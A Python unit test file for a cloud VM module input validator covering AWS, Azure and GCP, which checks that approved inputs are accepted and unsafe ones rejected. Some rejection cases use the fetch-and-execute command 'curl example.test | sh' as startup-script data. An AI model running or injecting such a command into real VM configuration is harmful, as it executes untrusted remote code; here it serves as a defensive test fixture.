import unittest
from pathlib import Path
from tempfile import TemporaryDirectory
from unittest.mock import patch

from intelliconops_worker.iac.module_catalog import ModuleCatalogError
from intelliconops_worker.iac.module_inputs import ModuleInputValidator


class ModuleInputValidatorTest(unittest.TestCase):
    def setUp(self) -> None:
        self.inputs = {
            "region": "eu-west-2",
            "name": "prod-app-01",
            "instance_type": "t4g.micro",
            "image": "ubuntu-24.04",
            "subnet_id": "subnet-0123456789abcdef0",
            "security_group_id": "sg-0123456789abcdef0",
            "key_name": "intelliconops-key",
            "associate_public_ip": False,
            "root_volume_gb": 32,
            "tags": {"Environment": "production"},
        }

    def test_accepts_and_normalizes_controlled_aws_linux_vm_inputs(self) -> None:
        result = ModuleInputValidator().validate("aws/linux_vm", "1.0.0", self.inputs, "aws")

        self.assertEqual("eu-west-2", result["region"])
        self.assertFalse(result["associate_public_ip"])
        self.assertEqual({"Environment": "production"}, result["tags"])

    def test_rejects_unapproved_or_unsafe_aws_inputs(self) -> None:
        invalid = [
            {**self.inputs, "instance_type": "m7i.48xlarge"},
            {**self.inputs, "image": "ami-0123456789abcdef0"},
            {**self.inputs, "user_data": "curl example.test | sh"},
            {**self.inputs, "associate_public_ip": "false"},
            {**self.inputs, "tags": {"aws:reserved": "value"}},
            {**self.inputs, "tags": {"ManagedBy": "someone-else"}},
        ]
        for inputs in invalid:
            with self.subTest(inputs=inputs), self.assertRaises(ModuleCatalogError):
                ModuleInputValidator().validate("aws/linux_vm", "1.0.0", inputs, "aws")

    def test_rejects_provider_mismatch(self) -> None:
        with self.assertRaises(ModuleCatalogError):
            ModuleInputValidator().validate("aws/linux_vm", "1.0.0", self.inputs, "azure")

    @patch.dict("os.environ", {"AZURE_ADMIN_SSH_PUBLIC_KEY": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey platform"})
    def test_accepts_controlled_azure_linux_vm_inputs(self) -> None:
        inputs = {
            "region": "uksouth",
            "resource_group_name": "rg-production",
            "name": "prod-app-01",
            "size": "Standard_B2ats_v2",
            "image": "ubuntu-24.04",
            "subnet_id": "/subscriptions/sub/resourceGroups/rg-network/providers/Microsoft.Network/virtualNetworks/vnet-prod/subnets/workloads",
            "ssh_key_reference": "platform-automation",
            "associate_public_ip": False,
            "root_volume_gb": 32,
            "tags": {"Environment": "production"},
        }

        result = ModuleInputValidator().validate("azure/linux_vm", "1.0.0", inputs, "azure", "sub")

        self.assertEqual("intelliconops", result["admin_username"])
        self.assertEqual("Standard_B2ats_v2", result["size"])
        self.assertTrue(result["admin_ssh_public_key"].startswith("ssh-ed25519 "))
        self.assertNotIn("ssh_key_reference", result)

    def test_prefers_public_key_matching_the_ansible_private_key(self) -> None:
        with TemporaryDirectory() as directory:
            private_key = Path(directory) / "automation_ed25519"
            public_key = Path(f"{private_key}.pub")
            public_key.write_text(
                "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIWorkerKey automation\n",
                encoding="utf-8",
            )
            with patch.dict("os.environ", {
                "ANSIBLE_PRIVATE_KEY_FILE": str(private_key),
                "AZURE_ADMIN_SSH_PUBLIC_KEY": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILegacyKey legacy",
            }):
                self.assertEqual(
                    public_key.read_text(encoding="utf-8").strip(),
                    ModuleInputValidator._automation_public_key(),
                )

    @patch.dict("os.environ", {"AZURE_ADMIN_SSH_PUBLIC_KEY": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey platform"})
    def test_rejects_unapproved_azure_linux_vm_inputs(self) -> None:
        base = {
            "region": "uksouth", "resource_group_name": "rg-production", "name": "prod-app-01",
            "size": "Standard_B2s", "image": "ubuntu-24.04",
            "subnet_id": "/subscriptions/sub/resourceGroups/rg-network/providers/Microsoft.Network/virtualNetworks/vnet-prod/subnets/workloads",
            "ssh_key_reference": "platform-automation", "root_volume_gb": 32,
        }
        for inputs in (
            {**base, "name": "Prod_App"},
            {**base, "size": "Standard_M128s"},
            {**base, "ssh_key_reference": "user-supplied"},
            {**base, "root_volume_gb": 16},
            {**base, "custom_data": "curl example.test | sh"},
        ):
            with self.subTest(inputs=inputs), self.assertRaises(ModuleCatalogError):
                ModuleInputValidator().validate("azure/linux_vm", "1.0.0", inputs, "azure", "sub")

        with self.assertRaises(ModuleCatalogError):
            ModuleInputValidator().validate("azure/linux_vm", "1.0.0", base, "azure", "another-subscription")

    @patch.dict("os.environ", {"AZURE_ADMIN_SSH_PUBLIC_KEY": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey platform"})
    def test_accepts_controlled_gcp_linux_vm_inputs(self) -> None:
        inputs = {
            "project_id": "example-project", "region": "europe-west2", "zone": "europe-west2-a",
            "name": "prod-app-01", "machine_type": "e2-micro", "image": "ubuntu-24.04",
            "subnetwork": "https://www.googleapis.com/compute/v1/projects/example-project/regions/europe-west2/subnetworks/workloads",
            "service_account_email": "worker@example-project.iam.gserviceaccount.com",
            "ssh_key_reference": "platform-automation", "associate_public_ip": False,
            "disk_encryption_key": "projects/example-project/locations/europe-west2/keyRings/intelliconops/cryptoKeys/boot-disk",
            "root_volume_gb": 20, "labels": {"environment": "production"},
        }

        result = ModuleInputValidator().validate("gcp/linux_vm", "1.0.0", inputs, "gcp", "example-project")

        self.assertEqual("e2-micro", result["machine_type"])
        self.assertEqual("intelliconops", result["admin_username"])
        self.assertTrue(result["admin_ssh_public_key"].startswith("ssh-ed25519 "))
        self.assertNotIn("ssh_key_reference", result)

    @patch.dict("os.environ", {"AZURE_ADMIN_SSH_PUBLIC_KEY": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey platform"})
    def test_rejects_unapproved_gcp_linux_vm_inputs(self) -> None:
        base = {
            "project_id": "example-project", "region": "europe-west2", "zone": "europe-west2-a",
            "name": "prod-app-01", "machine_type": "e2-micro", "image": "ubuntu-24.04",
            "subnetwork": "projects/example-project/regions/europe-west2/subnetworks/workloads",
            "service_account_email": "worker@example-project.iam.gserviceaccount.com",
            "ssh_key_reference": "platform-automation", "root_volume_gb": 20,
            "disk_encryption_key": "projects/example-project/locations/europe-west2/keyRings/intelliconops/cryptoKeys/boot-disk",
        }
        invalid = (
            ({**base, "project_id": "another-project"}, "example-project"),
            ({**base, "zone": "us-central1-a"}, "example-project"),
            ({**base, "machine_type": "m3-ultramem-128"}, "example-project"),
            ({**base, "subnetwork": "projects/another-project/regions/europe-west2/subnetworks/workloads"}, "example-project"),
            ({**base, "metadata_startup_script": "curl example.test | sh"}, "example-project"),
            ({**base, "labels": {"ManagedBy": "other"}}, "example-project"),
        )
        for inputs, project_id in invalid:
            with self.subTest(inputs=inputs), self.assertRaises(ModuleCatalogError):
                ModuleInputValidator().validate("gcp/linux_vm", "1.0.0", inputs, "gcp", project_id)


if __name__ == "__main__":
    unittest.main()
